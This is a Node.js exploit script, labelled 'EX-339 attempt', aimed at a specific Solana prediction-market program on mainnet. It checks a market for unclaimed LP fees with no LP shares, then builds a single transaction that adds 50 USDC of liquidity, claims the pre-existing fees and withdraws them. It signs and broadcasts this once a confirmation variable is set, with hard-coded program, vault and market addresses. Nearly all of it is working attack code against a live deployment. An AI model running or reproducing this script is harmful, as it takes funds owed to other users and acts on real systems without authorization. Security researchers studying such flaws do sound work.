#!/usr/bin/env node
// EX-339 attempt script (guarded; dry-run by default).
// Requires @solana/web3.js, @solana/spl-token, bs58 when actually building transactions.
// Reads SOLANA_RPC_URL and SOLANA_PRIVATE_KEY from env only. Never prints key material.
// Default mode: preflight + print planned instructions, no signing/broadcast.
// Broadcast only with CONFIRM_BROADCAST=YES.
const RPC = process.env.SOLANA_RPC_URL || 'https://api.mainnet-beta.solana.com';
const PROGRAM = 'EJMhw3BibsxMj8az8DsE1D8qUpUDyPSssX2tKpWQ3jeM';
const MARKET = 'BVQYgySANQ6TVhx1vhkfdtvAYKbXCigkafRAvUTkt4Uk';
const VAULT = '7244SWpLKd9VvinAtSEqtKbWNvjeM7RQRbZFEANs8JFT';
const AMM = 'AyWwV2BBnWMDTiD7nv4MF3vWHpB3MJNL2wDnSFxKH8Me';
const CONFIG = '3WRCybjfyHCWjt3i8biXUaPrz9VfqGxHRN4iReh7Jt58';
const USDC = 'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v';
const LP_AMOUNT = 50000000n; // min_liquidity = 50 USDC
const DISC = {
  add_liquidity: [181,157,89,67,143,182,52,72],
  claim_lp_fees: [72,86,212,142,60,38,74,75],
  withdraw: [183,18,70,156,148,109,161,34],
};
async function rpc(method, params) {
  const res = await fetch(RPC, { method:'POST', headers:{'content-type':'application/json'}, body:JSON.stringify({jsonrpc:'2.0', id:1, method, params}) });
  const j = await res.json(); if (j.error) throw new Error(JSON.stringify(j.error)); return j.result;
}
(async () => {
  const acc = await rpc('getAccountInfo', [MARKET, {encoding:'base64', commitment:'finalized'}]);
  const slot = acc.context.slot;
  const data = Buffer.from(acc.value.data[0], 'base64');
  const resolved = data[120] !== 0, voided = data[122] !== 0, paused = data[131] !== 0;
  const lpFees = data.readBigUInt64LE(218), lpShares = data.readBigUInt64LE(226);
  console.log(`[attempt] slot=${slot} resolved=${resolved} voided=${voided} paused=${paused} lp_fees=${lpFees} lp_shares=${lpShares}`);
  if (resolved || voided || paused) { console.error('ABORT: market inactive (MarketInactive 6020 blocks add_liquidity).'); process.exit(2); }
  if (lpFees === 0n || lpShares !== 0n) { console.error('ABORT: no orphan LP fees / existing LP shares present. Nothing to capture.'); process.exit(3); }
  if (lpFees < LP_AMOUNT) { console.error('ABORT: orphan fees below economic floor.'); process.exit(4); }
  console.log('[attempt] Planned instructions: add_liquidity(50 USDC) -> claim_lp_fees -> withdraw(claimed).');
  console.log('[attempt] Discriminators:', JSON.stringify(DISC));
  if (process.env.CONFIRM_BROADCAST !== 'YES') {
    console.log('[attempt] DRY-RUN ONLY: set CONFIRM_BROADCAST=YES (and install @solana/web3.js @solana/spl-token bs58) to build/sign/send.');
    return;
  }
  if (!process.env.SOLANA_PRIVATE_KEY) { console.error('REFUSING: SOLANA_PRIVATE_KEY env required for broadcast.'); process.exit(1); }
  const { Connection, Keypair, PublicKey, Transaction, SystemProgram } = require('@solana/web3.js');
  const { getOrCreateAssociatedTokenAccount, TOKEN_PROGRAM_ID } = require('@solana/spl-token');
  const bs58 = require('bs58');
  const conn = new Connection(RPC, 'finalized');
  const payer = Keypair.fromSecretKey(Buffer.from(process.env.SOLANA_PRIVATE_KEY.startsWith('[') ? JSON.parse(process.env.SOLANA_PRIVATE_KEY) : bs58.decode(process.env.SOLANA_PRIVATE_KEY)));
  const pk = payer.publicKey;
  const pv = new PublicKey(PROGRAM), market = new PublicKey(MARKET), vault = new PublicKey(VAULT), amm = new PublicKey(AMM), config = new PublicKey(CONFIG), mint = new PublicKey(USDC);
  const [gate] = PublicKey.findProgramAddressSync([Buffer.from('clob_gate'), market.toBuffer()], pv);
  const [allowed] = PublicKey.findProgramAddressSync([Buffer.from('clob_allow'), market.toBuffer(), pk.toBuffer()], pv);
  const [lpPos] = PublicKey.findProgramAddressSync([Buffer.from('clob_lp'), market.toBuffer(), pk.toBuffer()], pv);
  const [clobPos] = PublicKey.findProgramAddressSync([Buffer.from('clob_position'), market.toBuffer(), pk.toBuffer()], pv);
  const ata = await getOrCreateAssociatedTokenAccount(conn, payer, mint, pk);
  const u64 = n => { const b = Buffer.alloc(8); b.writeBigUInt64LE(BigInt(n)); return b; };
  const keys = (...a) => a.map(({pubkey, isSigner=false, isWritable=false}) => ({pubkey, isSigner, isWritable}));
  // NOTE: identical account ordering to pinned LiteSVM PoC; verify against deployed IDL before any live use.
  const addIx = { programId: pv, keys: keys({pubkey:market,isWritable:true},{pubkey:pk,isSigner:true,isWritable:true},{pubkey:ata.address,isWritable:true},{pubkey:vault,isWritable:true},{pubkey:amm,isWritable:true},{pubkey:lpPos,isWritable:true},{pubkey:TOKEN_PROGRAM_ID},{pubkey:SystemProgram.programId},{pubkey:config},{pubkey:gate},{pubkey:allowed}), data: Buffer.concat([Buffer.from(DISC.add_liquidity), u64(LP_AMOUNT)]) };
  const claimIx = { programId: pv, keys: keys({pubkey:market,isWritable:true},{pubkey:pk,isSigner:true,isWritable:true},{pubkey:lpPos,isWritable:true},{pubkey:clobPos,isWritable:true},{pubkey:SystemProgram.programId}), data: Buffer.from(DISC.claim_lp_fees) };
  const claim = Buffer.alloc(8); // expected claimable = lp_fees (pre-existing) for first LP
  const withdrawIx = { programId: pv, keys: keys({pubkey:market},{pubkey:clobPos,isWritable:true},{pubkey:vault,isWritable:true},{pubkey:ata.address,isWritable:true},{pubkey:pk,isSigner:true,isWritable:true},{pubkey:TOKEN_PROGRAM_ID}), data: Buffer.concat([Buffer.from(DISC.withdraw), u64(lpFees)]) };
  const tx = new Transaction().add(addIx, claimIx, withdrawIx);
  tx.feePayer = pk; tx.recentBlockhash = (await conn.getLatestBlockhash()).blockhash;
  tx.sign(payer);
  const sig = await conn.sendRawTransaction(tx.serialize(), {skipPreflight:false, maxRetries:3});
  console.log('broadcast signature:', sig);
})().catch(e => { console.error('attempt error:', e.message); process.exit(1); });
